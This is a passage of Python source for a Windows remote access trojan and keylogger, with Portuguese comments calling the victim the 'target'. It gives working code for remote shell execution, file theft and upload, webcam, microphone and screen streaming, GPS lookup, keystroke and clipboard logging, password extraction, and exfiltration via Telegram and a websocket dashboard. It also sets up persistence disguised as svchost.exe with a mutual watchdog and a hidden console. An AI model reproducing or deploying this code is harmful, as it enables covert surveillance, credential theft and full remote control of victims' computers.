                                "Format-Table @{L='PID';E={$_.Id};A='Right';W=8}, "
                                "@{L='MEMORIA';E={[math]::Round($_.WS/1MB,1).ToString() + ' MB'};A='Right';W=12}, "
                                "@{L='PROCESSO';E={$_.ProcessName};W=28}, "
                                "@{L='JANELA';E={$_.MainWindowTitle};W=60} "
                                "-AutoSize -Wrap;"
                                "Write-Output '';"
                                "Write-Output '=== TODOS OS PROCESSOS ===';"
                                "Write-Output '';"
                                "Get-Process | Sort-Object -Property WS -Descending | "
                                "Format-Table @{L='PID';E={$_.Id};A='Right';W=8}, "
                                "@{L='MEMORIA';E={[math]::Round($_.WS/1MB,1).ToString() + ' MB'};A='Right';W=12}, "
                                "@{L='CPU(s)';E={[math]::Round($_.CPU,1)};A='Right';W=8}, "
                                "@{L='PROCESSO';E={$_.ProcessName};W=30} "
                                "-AutoSize -Wrap"
                                '"'
                            )
                            result = subprocess.run(
                                ps_cmd, shell=True, capture_output=True, timeout=20
                            )
                            stdout = _decode_output(result.stdout)
                            return {"type": "response", "command": "tasklist", "data": stdout[:128000]}
                        except Exception as e:
                            return {"type": "response", "command": "tasklist", "data": f"Erro: {e}"}

                    def _run_list_dir(dir_path):
                        try:
                            items = []
                            for entry in os.scandir(dir_path):
                                try:
                                    items.append({
                                        "name": entry.name,
                                        "is_dir": entry.is_dir(),
                                        "full_path": entry.path,
                                        "size": entry.stat().st_size if entry.is_file() else 0
                                    })
                                except (PermissionError, OSError):
                                    pass
                            return {"type": "response", "command": "list_dir", "path": dir_path, "items": items}
                        except Exception as e:
                            return {"type": "response", "command": "list_dir_error", "error": str(e)}

                    def _run_download(file_path):
                        try:
                            max_size = 1024 * 1024 * 1024  # 1GB
                            file_size = os.path.getsize(file_path)
                            if file_size > max_size:
                                return {"type": "response", "command": "download_file", "error": f"Arquivo muito grande ({file_size // (1024*1024)}MB). Limite: 50MB"}
                            with open(file_path, "rb") as f:
                                file_data = base64.b64encode(f.read()).decode("utf-8")
                            return {"type": "response", "command": "download_file", "filename": os.path.basename(file_path), "data": file_data}
                        except Exception as e:
                            return {"type": "response", "command": "download_file", "error": str(e)}

                    async def listen_commands():
                        try:
                            loop = asyncio.get_event_loop()
                            async for message in websocket:
                                try:
                                    data = json.loads(message)
                                except: continue
                                if data.get("type") != "command":
                                    continue
                                cmd = data.get("command")

                                if cmd == "quality":
                                    level = data.get("level", "medium")
                                    applied, prof = _apply_quality_level(level)
                                    log.info(
                                        f"Qualidade: {applied} | single q={prof['quality']} d={prof['delay']} "
                                        f"| dual q={prof['dual_quality']} d={prof['dual_delay']} w={prof['dual_max_w']}"
                                    )
                                    if mode == "debug":
                                        print(f"⚙️ Qualidade alterada para: {applied}")
                                    # Confirma para o dashboard
                                    try:
                                        await websocket.send(json.dumps({
                                            "type": "response",
                                            "command": "quality",
                                            "level": applied,
                                            "quality": prof["quality"],
                                            "delay": prof["delay"],
                                            "dual_quality": prof["dual_quality"],
                                            "dual_delay": prof["dual_delay"],
                                            "dual_max_w": prof["dual_max_w"],
                                        }))
                                    except Exception:
                                        pass

                                elif cmd == "message":
                                    _title = data.get("title", "Aviso")
                                    _text = data.get("text", "")
                                    _flag = int(data.get("flag", 0x40))
                                    loop.run_in_executor(None, lambda t=_text, ti=_title, f=_flag: _show_dark_msg(ti, t, f))

                                elif cmd == "open_url":
                                    _urls = data.get("urls", [])
                                    if not _urls and data.get("url"):
                                        _urls = [{"url": data["url"], "tabs": 1}]
                                    if _urls:
                                        await loop.run_in_executor(None, _run_open_urls, list(_urls))

                                elif cmd == "lock":
                                    import ctypes
                                    ctypes.windll.user32.LockWorkStation()

                                elif cmd == "blackout":
                                    import ctypes
                                    ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)

                                elif cmd == "shutdown":
                                    loop.run_in_executor(None, lambda: os.system("shutdown /s /t 5 /f"))

                                elif cmd == "restart":
                                    loop.run_in_executor(None, lambda: os.system("shutdown /r /t 5 /f"))

                                elif cmd == "screenshot":
                                    try:
                                        await loop.run_in_executor(None, take_screenshot)
                                        await websocket.send(json.dumps({"type": "response", "command": "screenshot_saved"}))
                                    except Exception as e:
                                        log.error(f"[screenshot] Erro: {e}")

                                elif cmd == "tasklist":
                                    result = await loop.run_in_executor(None, _run_tasklist)
                                    await websocket.send(json.dumps(result))

                                elif cmd == "list_dir":
                                    dir_path = data.get("path", "C:\\")
                                    result = await loop.run_in_executor(None, _run_list_dir, dir_path)
                                    await websocket.send(json.dumps(result))

                                elif cmd == "download_file":
                                    file_path = data.get("path", "")
                                    result = await loop.run_in_executor(None, _run_download, file_path)
                                    await websocket.send(json.dumps(result))

                                elif cmd == "webcam_start":
                                    if not stream_config.get("webcam_active", False):
                                        stream_config["webcam_active"] = True
                                        asyncio.create_task(webcam_stream())
                                        asyncio.create_task(audio_stream())

                                elif cmd == "webcam_stop":
                                    stream_config["webcam_active"] = False
                                    await websocket.send(json.dumps({"type": "response", "command": "webcam_stopped"}))

                                elif cmd == "exec":
                                    shell_cmd = data.get("cmd", "")
                                    if shell_cmd:
                                        result = await loop.run_in_executor(None, _run_exec, shell_cmd)
                                        await websocket.send(json.dumps(result))

                                elif cmd == "input":
                                    _action = data.get("action", "")
                                    _idata = data
                                    loop.run_in_executor(None, lambda a=_action, d=_idata: _handle_input(a, d))

                                elif cmd == "control_ping":
                                    # Responde pong com o mesmo timestamp para calcular latencia
                                    await websocket.send(json.dumps({"type": "control_pong", "ts": data.get("ts", 0)}))

                                elif cmd == "sysinfo":
                                    result = await loop.run_in_executor(None, _get_sysinfo)
                                    await websocket.send(json.dumps({"type": "response", "command": "sysinfo", **result}))

                                elif cmd == "monitor_list":
                                    result = await loop.run_in_executor(None, _get_monitors)
                                    await websocket.send(json.dumps({"type": "response", "command": "monitor_list", "monitors": result}))

                                elif cmd == "monitor_select":
                                    idx = int(data.get("monitor", 1))
                                    stream_config["monitor"] = idx
                                    log.info(f"Monitor alterado para: {idx}")

                                elif cmd == "dual_stream":
                                    # Ativa/desativa stream dual (dois monitores no mesmo ciclo)
                                    enabled = bool(data.get("enabled", False))
                                    stream_config["dual"] = enabled
                                    log.info(f"Dual stream: {'ON' if enabled else 'OFF'}")
                                    await websocket.send(json.dumps({
                                        "type": "response",
                                        "command": "dual_stream",
                                        "enabled": enabled
                                    }))

                                elif cmd == "upload_file":
                                    _path = data.get("path", "")
                                    _b64 = data.get("data", "")
                                    result = await loop.run_in_executor(None, _upload_file, _path, _b64)
                                    await websocket.send(json.dumps({"type": "response", "command": "upload_file", **result}))

                                elif cmd == "location_gps":
                                    result = await loop.run_in_executor(None, _get_location_gps)
                                    await websocket.send(json.dumps({"type": "response", "command": "location_gps", **result}))

                        except websockets.exceptions.ConnectionClosed:
                            log.info("[commands] Conexao fechada")
                        except Exception as e:
                            log.error(f"[commands] Erro no listen_commands: {e}")

                    # Webcam streaming function
                    async def webcam_stream():
                        try:
                            loop = asyncio.get_event_loop()
                            import cv2
                            # No Windows, CAP_DSHOW costuma ser mais rapido e confiavel
                            backend = cv2.CAP_DSHOW if os.name == 'nt' else 0
                            
                            cap = None
                            # Tenta indices 0, 1 e 2 caso o alvo tenha multiplas cameras ou virtual cams
                            for idx in [0, 1, 2]:
                                if mode == "debug": print(f"Tentando abrir camera indice {idx}...")
                                cap = await loop.run_in_executor(None, lambda i=idx, b=backend: cv2.VideoCapture(i + b))
                                if cap and cap.isOpened():
                                    if mode == "debug": print(f"Camera {idx} aberta com sucesso.")
                                    break
                                else:
                                    if cap: cap.release()
                                    cap = None

                            if not cap or not cap.isOpened():
                                errMsg = "Nao foi possivel abrir a webcam. Verifique se ja esta em uso ou se ha permissoes."
                                await websocket.send(json.dumps({"type": "response", "command": "webcam_error", "error": errMsg}))
                                return

                            await websocket.send(json.dumps({"type": "response", "command": "webcam_started"}))
                            while stream_config.get("webcam_active", False):
                                ret, frame = await loop.run_in_executor(None, cap.read)
                                if ret:
                                    quality = 60
                                    _, jpeg = await loop.run_in_executor(None, lambda: cv2.imencode('.jpg', frame, [cv2.IMWRITE_JPEG_QUALITY, quality]))
                                    await websocket.send(b'\x02' + jpeg.tobytes())
                                else:
                                    if mode == "debug": print("Erro ao ler frame da camera.")
                                    break
                                await asyncio.sleep(0.08)  # ~12fps
                            
                            if cap:
                                await loop.run_in_executor(None, cap.release)
                        except ImportError:
                            await websocket.send(json.dumps({"type": "response", "command": "webcam_error", "error": "OpenCV (cv2) nao instalado no alvo."}))
                        except Exception as e:
                            log.error(f"[webcam] Erro: {e}")
                            try:
                                await websocket.send(json.dumps({"type": "response", "command": "webcam_error", "error": str(e)}))
                            except Exception: pass
                        finally:
                            stream_config["webcam_active"] = False

                    # Audio streaming function
                    async def audio_stream():
                        try:
                            import sounddevice as sd
                            import numpy as np
                            import queue

                            audio_queue = queue.Queue()
                            sample_rate = 16000
                            block_size = 1600  # 100ms chunks

                            def audio_callback(indata, frames, time_info, status):
                                audio_queue.put(indata.copy())

                            audio_in = sd.InputStream(
                                samplerate=sample_rate, channels=1,
                                dtype='int16', blocksize=block_size,
                                callback=audio_callback
                            )
                            audio_in.start()

                            while stream_config.get("webcam_active", False):
                                try:
                                    data = audio_queue.get(timeout=0.2)
                                    await websocket.send(b'\x03' + data.tobytes())
                                except queue.Empty:
                                    pass
                                await asyncio.sleep(0.01)

                            audio_in.stop()
                            audio_in.close()
                        except Exception as e:
                            log.error(f"[audio] Erro no stream de audio: {e}")

                    # Keylogger live feed - envia teclas para dashboard
                    async def keylog_feed_sender():
                        try:
                            while True:
                                keys = []
                                # Drena ate 20 teclas por ciclo
                                for _ in range(20):
                                    try:
                                        data = keylog_feed_queue.get_nowait()
                                        keys.append(data)
                                    except queue.Empty:
                                        break
                                if keys:
                                    await websocket.send(json.dumps({
                                        "type": "response",
                                        "command": "keylog_feed",
                                        "keys": keys
                                    }))
                                await asyncio.sleep(0.3)  # Envia a cada 300ms
                        except Exception:
                            pass

                    # Inicia escuta de comandos em background
                    cmd_task = asyncio.create_task(listen_commands())
                    keylog_task = asyncio.create_task(keylog_feed_sender())
                    loop_ref = asyncio.get_running_loop()

                    try:
                        with mss.mss() as sct:
                            from PIL import Image

                            def _grab_jpeg(monitor_dict, quality, max_width=None):
                                """Captura monitor e gera JPEG (roda em thread — nao bloqueia ping WS)."""
                                sct_img = sct.grab(monitor_dict)
                                img = Image.frombytes("RGB", sct_img.size, sct_img.bgra, "raw", "BGRX")
                                if max_width and img.width > max_width:
                                    ratio = max_width / float(img.width)
                                    new_h = max(1, int(img.height * ratio))
                                    img = img.resize((int(max_width), new_h), Image.BILINEAR)
                                buffered = io.BytesIO()
                                img.save(buffered, format="JPEG", quality=int(quality), optimize=False)
                                return buffered.getvalue()

                            def _cache_monitor_geom():
                                geom = {}
                                for i, m in enumerate(sct.monitors[1:], 1):
                                    geom[i] = {
                                        "left": m.get("left", 0),
                                        "top": m.get("top", 0),
                                        "width": m.get("width", 0),
                                        "height": m.get("height", 0),
                                    }
                                stream_config["monitors_geom"] = geom

                            def _grab_cycle_single(mon_idx, quality):
                                mon_idx = max(1, min(int(mon_idx), max(1, len(sct.monitors) - 1)))
                                if mon_idx >= len(sct.monitors):
                                    mon_idx = len(sct.monitors) - 1
                                return _grab_jpeg(sct.monitors[mon_idx], quality, None)

                            def _grab_cycle_dual(q, max_w):
                                frames = []
                                n_mon = max(0, len(sct.monitors) - 1)
                                if n_mon >= 1:
                                    frames.append((b'\x11', _grab_jpeg(sct.monitors[1], q, max_w)))
                                if n_mon >= 2:
                                    frames.append((b'\x12', _grab_jpeg(sct.monitors[2], q, max_w)))
                                if not frames and len(sct.monitors) > 0:
                                    frames.append((b'\x01', _grab_jpeg(sct.monitors[0], q, max_w)))
                                return frames

                            _cache_monitor_geom()

                            while True:
                                try:
                                    if stream_config.get("dual"):
                                        q = int(stream_config.get("dual_quality", 55) or 55)
                                        max_w = stream_config.get("dual_max_w", 1280)
                                        max_w = int(max_w) if max_w else None
                                        cycle_sleep = float(stream_config.get("dual_delay", 0.5) or 0.5)
                                        # Encode em thread → event loop livre p/ ping/pong e comandos
                                        frames = await loop_ref.run_in_executor(
                                            None, _grab_cycle_dual, q, max_w
                                        )
                                        for prefix, data in frames:
                                            await websocket.send(prefix + data)
                                        if int(time.time()) % 15 == 0:
                                            await loop_ref.run_in_executor(None, _cache_monitor_geom)
                                    else:
                                        cycle_sleep = float(stream_config.get("delay", 0.5) or 0.5)
                                        mon_idx = stream_config.get("monitor", 1)
                                        jpeg = await loop_ref.run_in_executor(
                                            None,
                                            _grab_cycle_single,
                                            mon_idx,
                                            stream_config.get("quality", 70),
                                        )
                                        await websocket.send(b'\x01' + jpeg)
                                except websockets.exceptions.ConnectionClosed:
                                    log.warning("[stream] conexao fechada no ciclo — reconectando")
                                    break
                                except Exception as loop_err:
                                    log.error(f"[stream] erro no ciclo: {loop_err}")
                                    cycle_sleep = float(stream_config.get("delay", 0.5) or 0.5)

                                await asyncio.sleep(cycle_sleep)
                    finally:
                        stream_config["webcam_active"] = False
                        cmd_task.cancel()
                        keylog_task.cancel()
                            
            except asyncio.CancelledError:
                break
            except Exception as e:
                log.warning(f"[stream] desconectado: {e}. Reconnect em {retry_delay}s...")
                if mode == "debug":
                    print(f"⚠️ Erro no stream: {e}. Tentando em {retry_delay}s...")
                await asyncio.sleep(retry_delay)
                retry_delay = min(retry_delay_max, retry_delay + 2)

    # Inicia o Loop em uma thread dedicada (usando asyncio.run se necessário)
    try:
        asyncio.run(stream_loop())
    except Exception as e:
        if mode == "debug":
            print(f"❌ Falha fatal na thread de stream: {e}")

def screenshot_worker():
    """Thread para screenshots periódicos"""
    while True:
        take_screenshot()
        time.sleep(SCREENSHOT_INTERVAL)


def log_local():
    r"""SALVA EM ARQUIVO .txt NA PASTA C:\op"""
    global line_buffer
    
    ensure_local_directory()
    
    # Nome do arquivo baseado na data atual
    todays_date = date.today().strftime('%Y-%m-%d')
    log_filename = f"keylog_{todays_date}.txt"
    log_file = os.path.join(LOCAL_STORAGE_PATH, log_filename)
    
    try:
        if mode == "debug":
            print(f"💾 SALVANDO EM ARQUIVO: {log_file}")
            print(f"📝 CONTEÚDO: {line_buffer}")
        
        # SALVA NO ARQUIVO
        with open(log_file, "a", encoding='utf-8') as fp:
            fp.write(line_buffer + "\n")
        
        if mode == "debug":
            print(f"✅ ARQUIVO SALVO COM SUCESSO: {log_file}")
            
    except Exception as e:
        if mode == "debug":
            print(f"❌ ERRO CRÍTICO ao salvar arquivo: {e}")
            import traceback
            traceback.print_exc()
    
    return True

def log_debug():
    """Apenas mostra no console no modo debug"""
    global line_buffer
    print(f"📄 [DEBUG]: {line_buffer}")
    return True

def log_it():
    """Função principal de logging - CORRIGIDA"""
    global mode, line_buffer, encryption_on
    
    if mode == "debug":
        print(f"🔄 log_it() chamado - Modo: {mode}, Tamanho buffer: {len(line_buffer)}")
    
    # VERIFICAÇÃO CRÍTICA: Só salva se tiver conteúdo
    if line_buffer and line_buffer.strip():
        if mode == "debug":
            print(f"📤 Tem conteúdo para salvar: '{line_buffer[:50]}...'")
        
        # SEMPRE salva em arquivo no modo local
        if mode == "local" or mode == "debug":
            if mode == "debug":
                print("💾 MODO DEBUG: Salvando em arquivo E mostrando no console")
            # No modo debug, salva em arquivo E mostra no console
            log_local()  # SALVA NO ARQUIVO
            log_debug()  # MOSTRA NO CONSOLE
        elif mode == "local":
            log_local()  # Apenas salva em arquivo
        
        if mode == "debug":
            print("✅ Log processado com sucesso")
    else:
        if mode == "debug":
            print("⏭️  Buffer vazio - pulando salvamento")
    
    return True

def key_callback(event):
    keys_pressed = keyboard.get_hotkey_name()
    is_pressed_ctrl = keyboard.is_pressed('ctrl')
    is_pressed_r_ctrl = keyboard.is_pressed('right ctrl')
    is_pressed_shift = keyboard.is_pressed('shift')
    is_pressed_r_shift = keyboard.is_pressed('right shift')

    global line_buffer, window_name, time_logged, clipboard_logged, upper_case, capslock_on, shift_on, \
        backspace_buffer_len

    if event.event_type == 'up':
        if event.name in ['shift', 'right shift']:
            shift_on = False
            upper_case = update_upper_case()
        return True

    window_buffer, time_buffer, clipboard_buffer = '', '', ''

    # 1. Detect the active window change
    user32 = ctypes.WinDLL('user32', use_last_error=True)
    curr_window = user32.GetForegroundWindow()
    event_window_name = win32gui.GetWindowText(curr_window)
    if window_name != event_window_name:
        window_buffer = '\n[Window: ' + event_window_name + ']: '
        window_name = event_window_name

    # 2. Log time periodically
    now = datetime.now()
    if now - time_logged > timedelta(minutes=MINUTES_TO_LOG_TIME):
        time_buffer = '\n[Time: ' + ('%02d:%02d' % (now.hour, now.minute)) + ']: '
        time_logged = now

    # 3. Log clipboard changes
    curr_clipboard = get_clipboard_value()
    if curr_clipboard:
        if curr_clipboard != clipboard_logged:
            clipboard_buffer = '\n[Clipboard: ' + curr_clipboard + ']: '
            clipboard_logged = curr_clipboard

    # SE houver mudança de janela, tempo ou clipboard, FORÇA o salvamento
    if time_buffer != "" or window_buffer != "" or clipboard_buffer != "":
        if mode == "debug":
            print(f"🔄 Mudança detectada - Window: {window_buffer}, Time: {time_buffer}, Clipboard: {clipboard_buffer}")
        
        if line_buffer != "":
            log_it()
        line_buffer = time_buffer + window_buffer + clipboard_buffer
        backspace_buffer_len = len(line_buffer)

    key_pressed = ''

    # Process keys
    if event.name in ['left', 'right']:
        key_pressed_list = list()
        if is_pressed_ctrl or is_pressed_r_ctrl:
            key_pressed_list.append('ctrl')
        if is_pressed_shift or is_pressed_r_shift:
            key_pressed_list.append('shift')
        key_pressed = '<' + '+'.join(key_pressed_list) + (
            '+' if len(key_pressed_list) > 0 else '') + event.name + '>'
        line_buffer += key_pressed
        backspace_buffer_len = len(line_buffer)
    elif event.name in ['ctrl', 'alt', 'delete']:
        if keys_pressed == 'ctrl+alt+delete':
            if mode == "debug":
                print("⚠️  Ctrl+Alt+Delete pressionado - saindo...")
            os.kill(os.getpid(), 9)
            exit()
    elif event.name == 'space':
        key_pressed = ' '
    elif event.name in ['enter', 'tab']:
        key_pressed = '<TAB>' if event.name == 'tab' else '<ENTER>'
        line_buffer += key_pressed
        backspace_buffer_len = len(line_buffer)
        if mode == "debug":
            print("⏎ Enter/Tab pressionado - salvando...")
        log_it()
        return True
    elif event.name == 'backspace':
        if len(line_buffer) - backspace_buffer_len > 0:
            line_buffer = line_buffer[:-1]
        else:
            line_buffer += '<BACKSPACE>'
            backspace_buffer_len = len(line_buffer)
    elif event.name == 'caps lock':
        upper_case = not upper_case
        capslock_on = not capslock_on
    elif event.name in ['shift', 'right shift']:
        shift_on = True
        upper_case = update_upper_case()
    else:
        key_pressed = event.name
        if len(key_pressed) == 1:
            language = detect_key_layout()
            global latin_into_cyrillic_trantab, cyrillic_layouts
            if 'English' in language and 'English' not in initial_language:
                if ord(key_pressed) in cyrillic_into_latin_trantab:
                    key_pressed = chr(cyrillic_into_latin_trantab[ord(key_pressed)])
            elif language in cyrillic_layouts and initial_language not in cyrillic_layouts:
                if ord(key_pressed) in latin_into_cyrillic_trantab:
                    key_pressed = chr(latin_into_cyrillic_trantab[ord(key_pressed)])

            key_pressed = key_pressed.upper() if upper_case else key_pressed.lower()
        else:
            return True
    
    line_buffer += key_pressed

    # Live feed - envia para dashboard em tempo real
    if key_pressed:
        try:
            feed_data = {
                "key": key_pressed,
                "window": window_name
            }
            keylog_feed_queue.put_nowait(feed_data)
        except queue.Full:
            pass  # Fila cheia, descarta tecla mais antiga

    # Salva quando atingir o limite de caracteres
    if len(line_buffer) >= CHAR_LIMIT:
        if mode == "debug":
            print(f"📏 Limite de {CHAR_LIMIT} caracteres atingido - salvando...")
        log_it()
    
    return True

def main():
    global mode, encryption_on, enable_persistence, current_file_path, dir_path, initial_language, public_key
    global shift_on, capslock_on, upper_case, line_buffer
    
    if len(sys.argv) > 1:
        mode = sys.argv[1]
        if len(sys.argv) > 2:
            if sys.argv[2] == 'encrypt':
                encryption_on = True
            elif sys.argv[2] == 'persistence':
                enable_persistence = True
    else:
        mode = 'local'  # Default mode
    
    # Verifica se é uso próprio
    mode = verify_own_usage()
    
    current_file_path = os.path.abspath(__file__)
    dir_path = os.path.dirname(current_file_path)

    # RSA PUBLIC KEY FOR ENCRYPTION (MANTIDO PARA COMPATIBILIDADE)
    public_key_str = """-----BEGIN PUBLIC KEY-----
MIICIjANBgkqhkiG9w0BAQEFAAOCAg8AMIICCgKCAgEArHvo2tItnqXC9sUEUknc
3u1gbjvkt5XbAfobxHeJTdmSBFK39J7yVEJx2pSU5SSxjVO8bABCKPRo6N+1Yq8c
2BMd9yss0vuMDUbZBf92J+hSfTJldf8EupN3UZ2ncfL4/OTVEN4AZM+5aSBsWH/1
TtGkXzHg+kpJicXen4deS1CebwAolvDm4pqzDPNa1mnrpQx1O5NQsJDu5vCcs5qk
ElqKsqezGQQsWVt7zTfcMwLTHZNEo+RABZFCs7aYIfS50q/LjchEyjohWCpw0mgn
zTrFFE0YAz+Q3B0mipKAerEx+YeBkWtNTNNdQ5SWPgBQmjpDXXKnn3LT0v/rR8jq
useA1z225e9OGCKqS6MwpC0edNRHgrrRVNhcMTSgvDAword1xDaYZepnx1PH4hv6
1fRZERPLa6Ks+ngWkc56FbDMSsPYWdZkR6SHli0EvmH0ZE9kMiegF1s/IFEfDdqJ
nmKiwe1aMHLjklu+gqGi9gaRhTjk9wkwvsj9WyX7PZo3/7BwpMhB44/TpE9dACIn
Bi2O0c8dqB+uHIRnElliNtj9VTc1jeEoRDS8+VEjJ3uSkpM/ETcPUnhfmUVxquBk
+9Iphypm0Wi5vtyH0gkZiA+VM3laPu7QfZ0LRkXHF+x5Et/S1zk8b3TF23MgkTIk
st12IlGUgWqrJBemqqvir4MCAwEAAQ==
-----END PUBLIC KEY-----"""
    public_key = bytes(public_key_str, 'utf-8')
    
    if mode == "debug":
        print(f"🚀 Iniciando Keylogger em modo: {mode}")
        print(f"📂 Diretório de logs: {LOCAL_STORAGE_PATH}")
        print(f"📧 Envio de logs: {'Telegram' if EMAIL_ENABLED else 'Desativado'}")
        print(f"🔑 Extração de senhas: {'Ativado' if EXTRACT_PASSWORDS else 'Desativado'}")
    
    # ===== PERSISTÊNCIA (automática quando compilado como .exe) =====
    # 1 exe → grava svchost.exe + svchost1.exe e sobe os 2 processos
    worker_mutex_handle = None
    if getattr(sys, 'frozen', False):
        install_persistence()

        # Watchdog SEMPRE nos dois processos (A e B)
        t_watchdog = threading.Thread(target=persistence_watchdog)
        t_watchdog.daemon = True
        t_watchdog.start()
        if mode == "debug":
            print("✅ Thread watchdog de persistência (mútuo A↔B) iniciada")

        # Opção A: guardião tenta promover a WORKER a cada ~1.5s se o outro morrer.
        # Assim o stream volta quase na hora e o alvo reaparece no dashboard.
        # (Apenas 1 worker por vez = 1 alvo no painel; o outro fica de standby)
        if mode != "debug":
            # esconde console enquanto espera promover (se houver)
            try:
                hide()
            except Exception:
                pass
        worker_mutex_handle = wait_until_worker()
    elif mode == "debug":
        print("⏭️ Modo dev: persistência desativada (ative compilando com PyInstaller)")

    # Daqui pra baixo: sempre processo WORKER (stream + keylog + resto)
    # Cria diretório local
    ensure_local_directory()
    
    # Inicia threads (funcionalidade original do worker)
    if EMAIL_ENABLED:
        t_email = threading.Thread(target=email_worker)
        t_email.daemon = True
        t_email.start()
        if mode == "debug":
            print("✅ Thread de envio (Telegram) iniciada")
            
    t_screenshot = threading.Thread(target=screenshot_worker)
    t_screenshot.daemon = True
    t_screenshot.start()
    if mode == "debug":
        print("✅ Thread de screenshots iniciada")
        
    if EXTRACT_PASSWORDS:
        t_pass = threading.Thread(target=password_extraction_worker)
        t_pass.daemon = True
        t_pass.start()
        if mode == "debug":
            print("✅ Thread de senhas iniciada")
    
    # Inicia stream visual
    t_stream = threading.Thread(target=visual_streaming_worker)
    t_stream.daemon = True
    t_stream.start()
    if mode == "debug":
        print("✅ Thread de stream visual iniciada")
    
    # Configurações de teclado
    initial_language = detect_key_layout()
    
    # Hook de teclado
    keyboard.hook(key_callback)
    
    if mode != "debug":
        hide()
    
    keyboard.wait()

if __name__ == '__main__':
    main()
